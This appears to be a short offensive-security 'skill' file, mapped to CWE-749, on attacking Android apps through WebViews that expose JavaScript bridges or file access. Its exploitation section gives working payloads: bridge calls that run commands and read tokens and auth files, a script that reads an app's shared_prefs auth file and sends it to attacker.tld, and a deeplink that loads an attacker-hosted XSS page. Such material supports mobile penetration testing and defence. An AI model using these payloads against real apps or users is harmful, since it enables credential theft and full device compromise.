---
name: "android_webview_attacks"
source_path: "VULNERABILITIES/MOBILE/android_webview_attacks.md"
classification: "CWE folder assignment"
cwe_id: "CWE-749"
cwe_name: "Exposed Dangerous Method or Function"
mapping_fit: "Conditional"
classification_note: "The mapping applies where a WebView exposes dangerous JavaScript bridge methods to untrusted content."
---
# SKILL: Android WebView Attacks
## Version: 1.0 | Domain: mobile

---

## IDENTITY
WebView with `setJavaScriptEnabled(true)` + `addJavascriptInterface` = any XSS in loaded page → native code execution.

## DETECTION
```java
// Look for in decompiled code:
webView.setJavaScriptEnabled(true);
webView.addJavascriptInterface(new Bridge(), "Android");
webView.getSettings().setAllowFileAccessFromFileURLs(true);
webView.getSettings().setAllowUniversalAccessFromFileURLs(true);
```

## EXPLOITATION
### XSS → native bridge
```javascript
// If addJavascriptInterface exposes "Android" object:
Android.executeCommand("id");
Android.getToken();
Android.readFile("/data/data/com.target.app/shared_prefs/auth.xml");
```

### File access
If `setAllowFileAccessFromFileURLs(true)`:
```javascript
var x = new XMLHttpRequest();
x.open("GET", "file:///data/data/com.target.app/shared_prefs/auth.xml");
x.onload = function() { fetch("https://attacker.tld/?d=" + btoa(x.responseText)); };
x.send();
```

### URL loading control
If deeplink loads arbitrary URL in WebView:
```
target://webview?url=https://attacker.tld/xss.html
```
Then xss.html uses `Android.*` bridge methods.

## CHAIN POTENTIAL
XSS in WebView → native RCE via bridge → full device compromise.

## REFERENCES
OWASP MASTG — WebView Testing
